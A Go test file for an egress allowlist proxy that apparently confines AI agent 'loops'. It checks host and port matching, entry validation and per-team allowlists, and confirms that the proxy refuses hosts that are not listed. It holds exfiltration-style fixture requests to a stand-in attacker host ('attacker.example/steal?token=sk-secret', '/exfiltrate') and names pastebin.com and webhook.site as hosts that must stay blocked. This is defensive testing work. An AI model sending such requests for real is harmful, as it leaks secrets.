package egress

import (
	"crypto/tls"
	"io"
	"net"
	"net/http"
	"net/http/httptest"
	"net/netip"
	"net/url"
	"os"
	"path/filepath"
	"slices"
	"strings"
	"testing"
)

func TestAllowlistMatching(t *testing.T) {
	allow := New([]string{"api.github.com", ".githubusercontent.com", "", "  API.Anthropic.com. ", "host.docker.internal:8080"})
	cases := []struct {
		host, port string
		want       bool
	}{
		{"api.github.com", "443", true},
		{"API.GitHub.com", "443", true},     // clients vary in case; DNS does not
		{"api.anthropic.com", "443", true},  // normalized on the way in
		{"api.anthropic.com.", "443", true}, // trailing-dot absolute form
		{"api.github.com", "80", true},      // both default ports
		{"objects.githubusercontent.com", "443", true},
		{"githubusercontent.com", "443", true}, // the dotted form covers its own apex
		{"github.com", "443", false},           // exact entries do not imply the parent
		{"evil-api.github.com", "443", false},  // suffix match must respect the dot
		{"attacker.com", "443", false},
		{"", "443", false},

		// An allowlisted host is not a tunnel to every port it listens on.
		{"api.github.com", "22", false},
		{"api.github.com", "5432", false},
		{"host.docker.internal", "8080", true},
		{"host.docker.internal", "22", false},
		{"host.docker.internal", "443", false}, // an explicit port replaces the defaults
		{"api.github.com", "", false},

		// The caller splits host from port; Allows does no parsing, and the
		// unsplit form must not sneak through.
		{"api.github.com:443", "443", false},
	}
	for _, testCase := range cases {
		if got := allow.Allows(testCase.host, testCase.port); got != testCase.want {
			t.Errorf("Allows(%q, %q) = %v, want %v", testCase.host, testCase.port, got, testCase.want)
		}
	}
}

// An entry an operator mistyped permits nothing, which is safe but silent —
// so it has to be rejected where it is accepted, not discovered as a host
// that will not resolve.
func TestValidateRejectsWhatWouldPermitNothing(t *testing.T) {
	for _, entry := range []string{
		"example.com", "example.com:8080", "  api.github.com  ", ".example.com", "host.docker.internal:65535",
		// a number short of the last label is a name, not an address (#901)
		"1e100.net", "123.example.com", "0x7f.example.com", "example.0xg",
		// an underscore or a hyphen beside a letter is part of a name (#2032)
		"my_db.example.com", "my-db.example.com", "-.example.com",
	} {
		if err := Validate(entry); err != nil {
			t.Errorf("Validate(%q) = %v, want nil", entry, err)
		}
	}
	for _, entry := range []string{
		"example.com:https",   // a scheme name where a port belongs
		"https://example.com", // a pasted URL
		"example.com/path",    // a host with a path
		"example.com:8080/",   // a URL's trailing slash
		"example.com:99999",   // outside the port range
		"example.com:0",       // ditto
		"example.com:-1",      // ditto, and a sign
		"user@example.com",    // not a host name
		"two hosts.example",   // ditto
		"exa\nmple.com",       // a newline in a host
		"exa\rmple.com",       // and a carriage return
		"::1",                 // IP literals are not host names
		"fe80::1",             // ditto, unbracketed
		"[fe80::1]:8080",      // ditto, bracketed
		"10.0.0.1",            // an IPv4 literal (#901)
		"169.254.169.254:80",  // ditto, a metadata service, with a port
		"10.0.0.1.",           // ditto, fully qualified
		"127.1",               // ditto, a short form inet_aton reads
		"2130706433",          // ditto, one decimal number
		"0x7f000001",          // ditto, hexadecimal
		"0X7F000001",          // ditto, upper case
		"0177.0.0.1",          // ditto, octal
		".10.0.0.1",           // ditto, as a domain form
		"example..com",        // an empty label
		".",                   // punctuation, not a host
		"",                    // nothing at all
		":443",                // a port with no host
		"*",                   // a wildcard, which a cloud environment would widen
		"*.example.com",       // stored, it permits nothing: Canonical reads it on the way in
		"*.",                  // the domain spelling with no domain
		"*.*.example.com",     // a wildcard past the leading one
		"**.example.com",      // ditto, doubled
		"*example.com",        // a wildcard with no dot after it
		"a*b.example.com",     // ditto, inside a label
		"api.*.example.com",   // ditto, inside the name
		".com",                // a domain form of one label: a whole top-level domain (#981)
		".com:443",            // ditto, with a port
		". ",                  // ditto, with no label at all
		".com.",               // ditto, with the trailing dot normalized away
	} {
		if err := Validate(entry); err == nil {
			t.Errorf("Validate(%q) = nil, want a complaint", entry)
		}
	}

	// And the rejected ones really would have permitted nothing.
	allow := New([]string{"example.com:https", "example.com:99999", "[fe80::1]:8080", "10.0.0.1", "0x7f000001", "."})
	for _, port := range []string{"80", "443", "99999", "8080"} {
		if allow.Allows("example.com", port) || allow.Allows("fe80::1", port) ||
			allow.Allows("10.0.0.1", port) || allow.Allows("0x7f000001", port) {
			t.Errorf("a malformed entry permitted something on port %s", port)
		}
	}
	// Entries() is the line an operator reads at boot to confirm the wall;
	// a rejected entry must leave nothing behind in it.
	if entries := allow.Entries(); len(entries) != 0 {
		t.Errorf("Entries() = %q, want nothing from entries that were all rejected", entries)
	}
}

// A port is validated as a number and matched as a string, so an entry whose
// intent is unambiguous is stored in the spelling a client will ask with
// rather than failed on a formality.
func TestPortSpellingIsCanonical(t *testing.T) {
	allow := New([]string{"example.com:0443", "other.example:+8080"})
	if !allow.Allows("example.com", "443") {
		t.Error("example.com:0443 must permit the port a client asks for, 443")
	}
	if !allow.Allows("other.example", "8080") {
		t.Error("other.example:+8080 must permit 8080")
	}
	for _, entry := range allow.Entries() {
		if strings.Contains(entry, "0443") || strings.Contains(entry, "+") {
			t.Errorf("Entries() shows an uncanonical port: %q", entry)
		}
	}
}

func TestDefaultHostsCoverTheWorkAndNothingElse(t *testing.T) {
	allow := New(DefaultHosts())
	for _, host := range []string{"api.anthropic.com", "github.com", "api.github.com", "proxy.golang.org",
		"pypi.org", "files.pythonhosted.org"} {
		if !allow.Allows(host, "443") {
			t.Errorf("default allowlist refuses %q, which a loop needs", host)
		}
	}
	for _, host := range []string{"pastebin.com", "attacker.example", "webhook.site"} {
		if allow.Allows(host, "443") {
			t.Errorf("default allowlist permits %q", host)
		}
	}
	// The hub is not compiled in: it lives on the gateway on the operator's
	// own port, and the runtime supplies that entry when it creates the proxy.
	if allow.Allows("host.docker.internal", "443") {
		t.Error("the gateway must not be allowlisted by default")
	}
}

// A refused host never reaches the network: the proxy answers 403 with the
// host named, and no dial is attempted (ADR-0028).
func TestProxyRefusesHostOffTheAllowlist(t *testing.T) {
	proxy := NewProxy(New([]string{"allowed.example"}), nil, nil)
	proxy.dial = func(string, string) (net.Conn, error) {
		t.Error("a refused host must not be dialed")
		return nil, io.EOF
	}
	front := httptest.NewServer(proxy)
	defer front.Close()

	resp, body := viaProxy(t, front.URL, "http://attacker.example/steal?token=sk-secret")
	if resp.StatusCode != http.StatusForbidden {
		t.Fatalf("status = %d, want 403", resp.StatusCode)
	}
	if !strings.Contains(body, "attacker.example") || !strings.Contains(body, "allowlist") {
		t.Fatalf("refusal must say what was refused and why: %q", body)
	}
}

// A refusal names the tool a loop asks for the host with, but not for a host
// the hub takes no request for: Langfuse's, its own machine, an IP address
// (#2048).
func TestARefusalNamesTheToolOnlyForAHostALoopCanAskFor(t *testing.T) {
	fixture := newRelayFixture(t)
	proxy := NewProxy(New([]string{"allowed.example"}), nil, nil).RefusingLangfuse(NewRelayConfig(fixture.path, nil))
	front := httptest.NewServer(proxy)
	defer front.Close()

	for target, askable := range map[string]bool{
		"http://pkg.example.dev/":           true,
		"http://allowed.example:8443/":      true,
		"http://langfuse.example/":          false,
		"http://langfuse-web:3000/":         false,
		"http://host.docker.internal:8080/": false,
		"http://10.0.0.1/":                  false,
		"http://[fe80::1]:8080/":            false,
	} {
		resp, body := viaProxy(t, front.URL, target)
		if resp.StatusCode != http.StatusForbidden {
			t.Errorf("%s: status = %d, want 403", target, resp.StatusCode)
		}
		if got := strings.Contains(body, "request_egress_host"); got != askable {
			t.Errorf("%s: the refusal names the tool = %v, want %v: %q", target, got, askable, body)
		}
	}
}

// An allowlisted host on a port it was not allowed on is refused before any
// dial: the gateway entry is the hub's port, not a tunnel to ssh or a
// database on the operator's machine (ADR-0028).
func TestProxyRefusesAllowedHostOnAnotherPort(t *testing.T) {
	proxy := NewProxy(New([]string{"gateway.example:8080"}), nil, nil)
	proxy.dial = func(string, string) (net.Conn, error) {
		t.Error("a refused port must not be dialed")
		return nil, io.EOF
	}
	front := httptest.NewServer(proxy)
	defer front.Close()

	for _, target := range []string{"http://gateway.example:22/", "http://gateway.example:5432/", "http://gateway.example/"} {
		resp, body := viaProxy(t, front.URL, target)
		if resp.StatusCode != http.StatusForbidden {
			t.Errorf("%s: status = %d, want 403", target, resp.StatusCode)
		}
		if !strings.Contains(body, "allowlist") {
			t.Errorf("%s: refusal must say why: %q", target, body)
		}
	}
}

// A client's proxy credentials are the proxy's to read, never the upstream's:
// Proxy-Authorization is hop-by-hop and is dropped before forwarding.
func TestProxyForwardsAllowedPlainHTTP(t *testing.T) {
	var relayed string
	upstream := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		relayed = r.Header.Get("Proxy-Authorization")
		w.Header().Set("X-Upstream", "yes")
		_, _ = io.WriteString(w, "hello from "+r.Host+r.URL.Path)
	}))
	defer upstream.Close()

	// The allowlist is checked on the name the client asked for; the dial
	// hook is what lets a test host name resolve to the stand-in server.
	proxy := NewProxy(New([]string{"allowed.example"}), nil, nil)
	proxy.dial = dialTo(upstream.Listener.Addr().String())
	front := httptest.NewServer(proxy)
	defer front.Close()

	withCredentials, _ := url.Parse(front.URL)
	withCredentials.User = url.UserPassword("loop", "fixture-proxy-password")
	resp, body := viaProxy(t, withCredentials.String(), "http://allowed.example/work")
	if resp.StatusCode != http.StatusOK {
		t.Fatalf("status = %d, want 200", resp.StatusCode)
	}
	if relayed != "" {
		t.Errorf("Proxy-Authorization was relayed upstream: %q", relayed)
	}
	if resp.Header.Get("X-Upstream") != "yes" {
		t.Errorf("upstream headers must reach the client: %v", resp.Header)
	}
	if !strings.Contains(body, "/work") {
		t.Errorf("body = %q", body)
	}
}

// CONNECT is the path that carries every https call a loop makes: the proxy
// opens a tunnel and never sees inside it.
func TestProxyTunnelsAllowedTLS(t *testing.T) {
	upstream := httptest.NewTLSServer(http.HandlerFunc(func(w http.ResponseWriter, _ *http.Request) {
		_, _ = io.WriteString(w, "tunnelled")
	}))
	defer upstream.Close()

	proxy := NewProxy(New([]string{"allowed.example"}), nil, nil)
	proxy.dial = dialTo(upstream.Listener.Addr().String())
	front := httptest.NewServer(proxy)
	defer front.Close()

	proxyURL, err := url.Parse(front.URL)
	if err != nil {
		t.Fatal(err)
	}
	client := &http.Client{Transport: &http.Transport{
		Proxy:           http.ProxyURL(proxyURL),
		TLSClientConfig: &tls.Config{InsecureSkipVerify: true}, //nolint:gosec // the stand-in server's cert is self-signed
	}}
	resp, err := client.Get("https://allowed.example/secret")
	if err != nil {
		t.Fatal(err)
	}
	defer resp.Body.Close()
	body, _ := io.ReadAll(resp.Body)
	if string(body) != "tunnelled" {
		t.Fatalf("body = %q, want the upstream's own response through the tunnel", body)
	}

	resp2, err := client.Get("https://attacker.example/exfiltrate")
	if err == nil {
		defer resp2.Body.Close()
		t.Fatalf("a CONNECT to a refused host must fail, got %d", resp2.StatusCode)
	}
	// Go reports a failed CONNECT by the proxy's status text.
	if !strings.Contains(err.Error(), "Forbidden") {
		t.Fatalf("err = %v, want the proxy's refusal surfaced to the client", err)
	}
}

func viaProxy(t *testing.T, proxyBase, target string) (*http.Response, string) {
	t.Helper()
	proxyURL, err := url.Parse(proxyBase)
	if err != nil {
		t.Fatal(err)
	}
	client := &http.Client{Transport: &http.Transport{Proxy: http.ProxyURL(proxyURL)}}
	resp, err := client.Get(target)
	if err != nil {
		t.Fatal(err)
	}
	defer resp.Body.Close()
	body, err := io.ReadAll(resp.Body)
	if err != nil {
		t.Fatal(err)
	}
	return resp, string(body)
}

// dialTo sends every allowed dial to one address, standing in for the DNS the
// proxy would do in a container.
func dialTo(addr string) func(string, string) (net.Conn, error) {
	return func(network, _ string) (net.Conn, error) {
		return net.Dial(network, addr)
	}
}

// loopbackSubnet stands in for the interfaces' answer: every proxy address
// in these tests is on loopback.
func loopbackSubnet(netip.Addr) (netip.Prefix, bool) {
	return netip.MustParsePrefix("127.0.0.0/8"), true
}

// The operator's extra hosts reach every loop the file names and move when
// the file does: the hub adds and removes one without recreating the proxy
// (#542). The file is re-read when its bytes change, whatever its stamp
// says, and one that can't be parsed keeps the last good read.
func TestProxyGivesEveryLoopTheFleetEntries(t *testing.T) {
	upstream := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		_, _ = io.WriteString(w, "ok")
	}))
	defer upstream.Close()

	path := filepath.Join(t.TempDir(), "fleet.json")
	write := func(content string) {
		t.Helper()
		if err := os.WriteFile(path, []byte(content), 0o600); err != nil {
			t.Fatal(err)
		}
	}
	proxy := NewProxy(New(nil), NewFleetFile(path, nil), nil)
	proxy.dial = dialTo(upstream.Listener.Addr().String())
	proxy.subnet = loopbackSubnet
	front := httptest.NewServer(proxy)
	defer front.Close()
	status := func(target string) int {
		t.Helper()
		resp, _ := viaProxy(t, front.URL, target)
		return resp.StatusCode
	}

	if got := status("http://pkg.example/"); got != http.StatusForbidden {
		t.Fatalf("before the host is added = %d, want 403", got)
	}
	write(`{"fleet":["pkg.example"],"loops":[{"address":"127.0.0.1","id":"l1"}]}`)
	if got := status("http://pkg.example/"); got != http.StatusOK {
		t.Errorf("after the host is added = %d, want 200", got)
	}

	// a same-size rewrite in the same second, as docker cp leaves one,
	// is still a change
	before, err := os.Stat(path)
	if err != nil {
		t.Fatal(err)
	}
	write(`{"fleet":["pkg.exampla"],"loops":[{"address":"127.0.0.1","id":"l1"}]}`)
	if err := os.Chtimes(path, before.ModTime(), before.ModTime()); err != nil {
		t.Fatal(err)
	}
	if after, _ := os.Stat(path); after.Size() != before.Size() {
		t.Fatalf("the rewrite must keep the size to test this: %d, was %d", after.Size(), before.Size())
	}
	if got := status("http://pkg.example/"); got != http.StatusForbidden {
		t.Errorf("after a same-size, same-stamp rewrite took the host away = %d, want 403", got)
	}
	if got := status("http://pkg.exampla/"); got != http.StatusOK {
		t.Errorf("after a same-size, same-stamp rewrite gave a host = %d, want 200", got)
	}

	write(`{"fleet":`)
	if got := status("http://pkg.exampla/"); got != http.StatusOK {
		t.Errorf("after an unparseable rewrite = %d, want 200 from the last good read", got)
	}
	write(`{"loops":[{"address":"127.0.0.1","id":"l1"}]}`)
	if got := status("http://pkg.exampla/"); got != http.StatusForbidden {
		t.Errorf("after the host is removed = %d, want 403", got)
	}
}

// A loop reaches its team's extra hosts and the fleet's; a loop of no team,
// or of another, doesn't reach the team's; and a request the file names no
// loop for reaches the proxy's own list alone, the fleet's hosts refused
// too (#1737). The loop is the proxy address the request came in on, with
// its sender on that address's subnet.
func TestProxyGivesALoopItsTeamsHosts(t *testing.T) {
	upstream := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		_, _ = io.WriteString(w, "ok")
	}))
	defer upstream.Close()
	path := filepath.Join(t.TempDir(), "fleet.json")
	file := `{"fleet":["fleet.example"],"loops":[` +
		`{"address":"127.0.0.1","id":"red-loop","team":["red.example"]},` +
		`{"address":"127.0.0.2","id":"lone-loop"}]}`
	if err := os.WriteFile(path, []byte(file), 0o600); err != nil {
		t.Fatal(err)
	}
	proxy := NewProxy(New([]string{"builtin.example"}), NewFleetFile(path, nil), nil)
	proxy.dial = dialTo(upstream.Listener.Addr().String())
	proxy.subnet = loopbackSubnet
	// each front is the proxy's address on one loop's network
	frontAt := func(address string) string {
		t.Helper()
		listener, err := net.Listen("tcp", address+":0")
		if err != nil {
			t.Skipf("no loopback address %s here: %v", address, err)
		}
		front := httptest.NewUnstartedServer(proxy)
		front.Listener = listener
		front.Start()
		t.Cleanup(front.Close)
		return front.URL
	}
	red, lone, unnamed := frontAt("127.0.0.1"), frontAt("127.0.0.2"), frontAt("127.0.0.3")
	for _, tc := range []struct {
		from, name, target string
		want               int
	}{
		{red, "a red loop", "http://red.example/", http.StatusOK},
		{red, "a red loop", "http://fleet.example/", http.StatusOK},
		{red, "a red loop", "http://builtin.example/", http.StatusOK},
		{lone, "a loop of no team", "http://red.example/", http.StatusForbidden},
		{lone, "a loop of no team", "http://fleet.example/", http.StatusOK},
		{unnamed, "an address the file doesn't name", "http://fleet.example/", http.StatusForbidden},
		{unnamed, "an address the file doesn't name", "http://red.example/", http.StatusForbidden},
		{unnamed, "an address the file doesn't name", "http://builtin.example/", http.StatusOK},
	} {
		if resp, _ := viaProxy(t, tc.from, tc.target); resp.StatusCode != tc.want {
			t.Errorf("%s asking for %s = %d, want %d", tc.name, tc.target, resp.StatusCode, tc.want)
		}
	}

	// a sender off the address's subnet is no loop of the file's
	proxy.subnet = func(netip.Addr) (netip.Prefix, bool) { return netip.MustParsePrefix("10.0.0.0/8"), true }
	if resp, _ := viaProxy(t, red, "http://red.example/"); resp.StatusCode != http.StatusForbidden {
		t.Errorf("a sender off the red address's subnet asking for red's host = %d, want 403", resp.StatusCode)
	}
}

// Canonical keys a stored list: two spellings of one entry are one entry,
// and a port of its own survives in decimal.
func TestCanonical(t *testing.T) {
	for entry, want := range map[string]string{
		"PKG.Example.dev.":     "pkg.example.dev",
		" .internal.example ":  ".internal.example",
		"pkg.example.dev:0443": "pkg.example.dev:443",
		"tracker.example:8080": "tracker.example:8080",
		"*.example.com":        ".example.com", // the domain form, as operators also write it (#972)
		" *.Example.COM. ":     ".example.com",
		"*.example.com:8443":   ".example.com:8443",
	} {
		got, err := Canonical(entry)
		if err != nil || got != want {
			t.Errorf("Canonical(%q) = %q, %v; want %q", entry, got, err, want)
		}
		if HasPort(entry) != strings.Contains(want, ":") {
			t.Errorf("HasPort(%q) = %v", entry, HasPort(entry))
		}
	}
	if _, err := Canonical("https://pkg.example.dev/"); err == nil {
		t.Error("Canonical accepted a URL")
	}
	// A domain form of one label is refused in either spelling (#981), with a
	// message that names the fix. Two labels is the floor, so .co.uk, a public
	// suffix, still passes: telling one apart takes a list we don't carry.
	for _, entry := range []string{".com", "*.com", ".com:443", ". "} {
		if _, err := Canonical(entry); err == nil || !strings.Contains(err.Error(), "name the domain, not a top-level one") {
			t.Errorf("Canonical(%q) = %v, want the top-level refusal", entry, err)
		}
	}
	for _, entry := range []string{".example.com", ".co.uk"} {
		if _, err := Canonical(entry); err != nil {
			t.Errorf("Canonical(%q) = %v, want it accepted", entry, err)
		}
	}

	// Both spellings of the domain form land on the same rule at the wall.
	for _, entry := range []string{"*.example.com", ".example.com"} {
		canonical, _ := Canonical(entry)
		allow := New([]string{canonical})
		if !allow.Allows("example.com", "443") || !allow.Allows("api.example.com", "443") || allow.Allows("example.org", "443") {
			t.Errorf("New(%q) does not allow exactly example.com and everything under it", entry)
		}
		if entries := allow.Entries(); !slices.Equal(entries, []string{".example.com:443", ".example.com:80"}) {
			t.Errorf("New(%q).Entries() = %q, want the dotted form", entry, entries)
		}
	}

	// An entry stored with a * before the hub read the spelling stays inert:
	// reading it at the wall would open a domain on upgrade that the operator
	// never saw opened.
	legacy := New([]string{"*.legacy.example"})
	if legacy.Allows("legacy.example", "443") || legacy.Allows("api.legacy.example", "443") || len(legacy.Entries()) != 0 {
		t.Errorf("a stored *.legacy.example permits %q, want nothing", legacy.Entries())
	}
}

// A pasted URL is refused as a URL, whichever part of it a port could be
// read from.
func TestAURLIsRefusedAsAURL(t *testing.T) {
	for _, entry := range []string{"https://db.example.com", "https://db.example.com/x", "https://db.example.com:5432/x", "db.example.com:5432/x", "db.example.com/x"} {
		if err := Validate(entry); err == nil || !strings.Contains(err.Error(), "a host, not a URL") {
			t.Errorf("Validate(%q) = %v, want it refused as a URL", entry, err)
		}
	}
}

// What a paste carries around a host, or between two, isn't part of a name:
// stored with it, the entry would be listed and permit nothing.
func TestAHostWithItsPunctuationIsRefused(t *testing.T) {
	for _, entry := range []string{"`db.example.com`", "'db.example.com'", "\"db.example.com\"", "<db.example.com>", "(db.example.com)", "db.example.com;", "a.example.com,b.example.com"} {
		if _, err := Canonical(entry); err == nil || !strings.Contains(err.Error(), "not a host name") {
			t.Errorf("Canonical(%q) = %v, want it refused as no host name", entry, err)
		}
	}
}

// A pasted bulleted list sends its bullets as entries of their own. None is
// a name, so each is refused, with a reason that says what it lacks (#2032).
func TestAnEntryWithNoLetterOrDigitIsRefused(t *testing.T) {
	for _, entry := range []string{"-", " - ", "--", "-:443", "*.-", ".-.-", "_", "•", "–"} {
		if _, err := Canonical(entry); err == nil || !strings.Contains(err.Error(), "no letter or digit") {
			t.Errorf("Canonical(%q) = %v, want it refused for having no letter or digit", entry, err)
		}
	}
}
